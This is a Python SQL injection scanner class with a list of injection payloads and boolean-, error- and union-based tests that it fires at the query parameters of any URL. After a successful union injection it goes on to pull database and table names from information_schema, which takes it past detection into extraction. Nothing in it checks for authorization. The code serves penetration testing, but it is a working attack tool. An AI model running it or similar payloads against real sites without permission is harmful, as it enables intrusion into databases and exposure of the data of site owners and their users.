import requests
import re
import time
import logging
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

logger = logging.getLogger(__name__)

class SQLiScanner:
    def __init__(self):
        self.timeout = 10
        self.payloads = [
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            '" OR "1"="1',
            "' OR 1=1 --",
            '" OR 1=1 --',
            "'",
            "''",
            "' AND 1=0 UNION ALL SELECT NULL--",
            "' AND SLEEP(3)--",
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
        ]
        
        self.error_patterns = [
            r"SQL syntax.*MySQL",
            r"Warning.*mysql_",
            r"MySQLSyntaxErrorException",
            r"PostgreSQL.*ERROR",
            r"Warning.*pg_",
            r"Driver.*SQL.*Server",
            r"OLE DB.*SQL Server",
            r"Microsoft SQL Native Client",
            r"ODBC SQL Server Driver",
            r"Oracle error",
            r"Warning.*oci_",
        ]
    
    def test_url(self, url):
        logger.info(f"Testing URL: {url}")
        results = {
            'vulnerable': False,
            'vulnerabilities': [],
            'databases': [],
            'tables': [],
            'test_count': 0,
            'duration': 0
        }
        
        start_time = time.time()
        
        try:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            if not params:
                return {'error': 'URL parametresi bulunamadi', 'vulnerable': False}
            
            for param_name in params.keys():
                logger.info(f"Testing parameter: {param_name}")
                
                vuln = self._test_boolean_based(url, param_name)
                if vuln:
                    results['vulnerable'] = True
                    results['vulnerabilities'].append(vuln)
                
                vuln = self._test_error_based(url, param_name)
                if vuln:
                    results['vulnerable'] = True
                    results['vulnerabilities'].append(vuln)
                
                vuln = self._test_union_based(url, param_name)
                if vuln:
                    results['vulnerable'] = True
                    results['vulnerabilities'].append(vuln)
                    
                    dbs = self._extract_databases(url, param_name, vuln.get('columns', 2))
                    if dbs:
                        results['databases'] = dbs
                    
                    tables = self._extract_tables(url, param_name, vuln.get('columns', 2))
                    if tables:
                        results['tables'] = tables
                
                results['test_count'] += len(self.payloads)
            
            results['duration'] = time.time() - start_time
            return results
            
        except Exception as e:
            logger.error(f"Test error: {e}")
            return {'error': str(e), 'vulnerable': False, 'duration': time.time() - start_time}
    
    def _test_boolean_based(self, url, param_name):
        try:
            normal_response = requests.get(url, timeout=self.timeout)
            normal_length = len(normal_response.content)
            
            true_payload = "' OR '1'='1"
            test_url = self._inject_payload(url, param_name, true_payload)
            true_response = requests.get(test_url, timeout=self.timeout)
            
            false_payload = "' AND '1'='0"
            test_url = self._inject_payload(url, param_name, false_payload)
            false_response = requests.get(test_url, timeout=self.timeout)
            
            if len(true_response.content) != len(false_response.content):
                return {
                    'type': 'Boolean-based',
                    'parameter': param_name,
                    'payload': true_payload,
                    'confidence': 'High'
                }
        except:
            pass
        return None
    
    def _test_error_based(self, url, param_name):
        try:
            for payload in ["'", "''", "'\""]:
                test_url = self._inject_payload(url, param_name, payload)
                response = requests.get(test_url, timeout=self.timeout)
                
                for pattern in self.error_patterns:
                    match = re.search(pattern, response.text, re.IGNORECASE)
                    if match:
                        return {
                            'type': 'Error-based',
                            'parameter': param_name,
                            'payload': payload,
                            'confidence': 'High',
                            'error': match.group(0)[:100]
                        }
        except:
            pass
        return None
    
    def _test_union_based(self, url, param_name):
        try:
            for col_count in range(1, 11):
                nulls = ','.join(['NULL'] * col_count)
                payload = f"' UNION SELECT {nulls}--"
                test_url = self._inject_payload(url, param_name, payload)
                
                response = requests.get(test_url, timeout=self.timeout)
                
                if response.status_code == 200 and 'error' not in response.text.lower():
                    return {
                        'type': 'Union-based',
                        'parameter': param_name,
                        'payload': payload,
                        'confidence': 'High',
                        'columns': col_count
                    }
        except:
            pass
        return None
    
    def _extract_databases(self, url, param_name, col_count):
        databases = []
        try:
            nulls = ','.join(['NULL'] * (col_count - 1))
            payload = f"' UNION SELECT schema_name,{nulls} FROM information_schema.schemata--"
            test_url = self._inject_payload(url, param_name, payload)
            response = requests.get(test_url, timeout=self.timeout)
            
            db_matches = re.findall(r'\b[a-zA-Z][a-zA-Z0-9_]{2,30}\b', response.text)
            
            common_dbs = ['information_schema', 'mysql', 'performance_schema', 'sys', 'test']
            for match in db_matches:
                if match.lower() not in common_dbs and match not in databases:
                    databases.append(match)
                    if len(databases) >= 10:
                        break
            
            return databases
        except:
            return []
    
    def _extract_tables(self, url, param_name, col_count):
        tables = []
        try:
            nulls = ','.join(['NULL'] * (col_count - 1))
            payload = f"' UNION SELECT table_name,{nulls} FROM information_schema.tables WHERE table_schema!=\'information_schema\'--"
            test_url = self._inject_payload(url, param_name, payload)
            response = requests.get(test_url, timeout=self.timeout)
            
            table_matches = re.findall(r'\b[a-zA-Z][a-zA-Z0-9_]{2,30}\b', response.text)
            
            for match in table_matches:
                if match not in tables and len(match) > 2:
                    tables.append(match)
                    if len(tables) >= 20:
                        break
            
            return tables
        except:
            return []
    
    def _inject_payload(self, url, param_name, payload):
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        if param_name in params:
            params[param_name] = [payload]
        
        new_query = urlencode(params, doseq=True)
        new_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment))
        return new_url
